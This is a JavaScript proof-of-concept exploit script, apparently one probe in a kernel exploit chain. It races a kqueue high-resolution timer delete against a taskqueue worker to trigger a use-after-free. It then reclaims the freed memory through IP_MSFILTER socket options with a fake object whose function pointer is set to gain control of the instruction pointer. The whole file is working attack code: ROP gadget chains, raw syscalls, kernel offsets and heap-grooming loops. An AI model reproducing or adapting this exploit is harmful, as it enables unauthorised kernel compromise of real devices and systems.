// probe106 — hrt expiry race: same-tick delete, three attempts.
//
// hz is 1000, so the 1 ms hrt timer fires on tick T, while a 1.05/1.2 ms
// nanosleep rounds up to tick T+1 (2 ms), giving the worker a whole ms to
// drain the decoys (probe104/105 clean misses). This version sleeps exactly
// 1 ms, so the nanosleep wakeup and the callout happen on the same tick, and
// EV_DELETE races the worker directly. Each attempt adds 64 more decoy tasks,
// so the taskqueue backlog grows: 64, 128, 192 when the victim fires.
//
// The reclaim is the transient 128-byte IP_MSFILTER kss with the fake hook
// (ta_func = 0xffffffffdeadbeef). Panic-prone: RIP 0xffffffffdeadbeef means
// controlled RIP; any other fault is the plain UAF; clean = missed.
const P106_IFINDEX = 1;
const P106_ATTEMPTS = 3;
const P106_DECOYS = 64;
const P106_CANARY = 0xffffffffdeadbeefn;
const P106_ARG = 0x4141414141414141n;

function poc_run() {
  const b = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const t = native_context.targets;
  const backing = native_context.stage.backing;
  const SOCK = b + 0x1bb10;
  const KQUEUE = b + 0x1d2d0;
  const KEVENT = b + 0x1b4b0;
  const MOV_EDI = native_context.module + 0x25b5a51;

  const ts = malloc(16);
  write64(ts, 0);
  write64(ts + 8, 1000000); // exactly 1 tick at hz=1000

  const tsTail = malloc(16);
  write64(tsTail, 0);
  write64(tsTail + 8, 10000000);

  const fake = malloc(128);
  for (let i = 0; i < 128; i++) write8(fake + i, 0);
  write8(fake, 0x10);
  write8(fake + 1, 2);
  write16(fake + 2, 0);
  write32(fake + 4, 0x0100007f);
  write64(fake + 0x30, P106_CANARY);
  write64(fake + 0x38, P106_ARG);
  write64(fake + 0x48, 0);
  write64(fake + 0x50, 0);
  write64(fake + 0x58, P106_CANARY);
  write64(fake + 0x60, P106_ARG);

  const calls = [];
  const nextSlot = () => backing + RESULT_OFF + (calls.length + 1) * 8;

  const sockSlot = (() => {
    const slot = nextSlot();
    calls.push({ address: SOCK, args: [2, 2, 0], tag: 'sock4' });
    return slot;
  })();

  const rawSetsockopt = (optname, value, length, tag) => {
    const self = nextSlot();
    calls.push({
      raw: [
        t.pop_rax, 105,
        t.pop_rdi, sockSlot,
        MOV_EDI,
        t.pop_rsi, 0,
        t.pop_rdx, optname,
        t.pop_rcx, value,
        t.pop_r8, length,
        t.pop_r9, 0,
        t.syscall_wrapper,
        t.pop_rdi, self,
        t.store_rax,
      ],
      tag,
    });
  };

  const groups = [0x010101e8, 0x020101e8, 0x030101e8];
  const msf = [];
  for (const group of groups) {
    const gr = malloc(0x88);
    for (let i = 0; i < 0x88; i++) write8(gr + i, 0);
    write32(gr, P106_IFINDEX);
    write8(gr + 8, 0x10);
    write8(gr + 9, 2);
    write16(gr + 10, 0);
    write32(gr + 12, group);
    rawSetsockopt(0x800050, gr, 0x88, 'join');

    const m = malloc(0x98);
    for (let i = 0; i < 0x98; i++) write8(m + i, 0);
    write32(m, P106_IFINDEX);
    write32(m + 4, 1);
    write32(m + 8, 1);
    write8(m + 0x10, 0x10);
    write8(m + 0x11, 2);
    write16(m + 0x12, 0);
    write32(m + 0x14, group);
    write64(m + 0x90, fake);
    msf.push(m);
  }

  const kqSlot = (() => {
    const slot = nextSlot();
    calls.push({ address: KQUEUE, args: [], tag: 'kq' });
    return slot;
  })();

  const rawKevent = (change, nchanges, tag) => {
    const self = nextSlot();
    calls.push({
      raw: [
        t.pop_rax, 363,
        t.pop_rdi, kqSlot,
        MOV_EDI,
        t.pop_rsi, change,
        t.pop_rdx, nchanges,
        t.pop_rcx, 0,
        t.pop_r8, 0,
        t.pop_r9, 0,
        KEVENT,
        t.pop_rdi, self,
        t.store_rax,
      ],
      tag,
    });
  };

  for (let attempt = 0; attempt < P106_ATTEMPTS; attempt++) {
    const entries = P106_DECOYS + 1;
    const ch = malloc(entries * 0x20);
    const victim = 0x4300 + attempt;
    for (let i = 0; i < entries; i++) {
      const p = ch + i * 0x20;
      write64(p, i === entries - 1 ? victim : 0x6000 + attempt * 0x100 + i);
      write16(p + 8, -15);
      write16(p + 10, 0x11);
      write32(p + 12, 0);
      write64(p + 16, ts);
      write64(p + 24, 0);
    }
    rawKevent(ch, entries, 'arm' + attempt);
    calls.push({ rax: 240, address: t.syscall_wrapper, args: [ts, 0, 0, 0, 0, 0], tag: 'sleep' + attempt });

    const del = malloc(0x20);
    write64(del, victim);
    write16(del + 8, -15);
    write16(del + 10, 0x2);
    write32(del + 12, 0);
    write64(del + 16, 0);
    write64(del + 24, 0);
    rawKevent(del, 1, 'del' + attempt);

    for (let i = 0; i < msf.length; i++) rawSetsockopt(0x80004a, msf[i], 0x98, 'msf' + attempt + '_' + i);
  }

  calls.push({ rax: 240, address: t.syscall_wrapper, args: [tsTail, 0, 0, 0, 0, 0], tag: 'tail' });
  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });

  globalThis.PROBE_OUTPUTS = [];
  return calls;
}
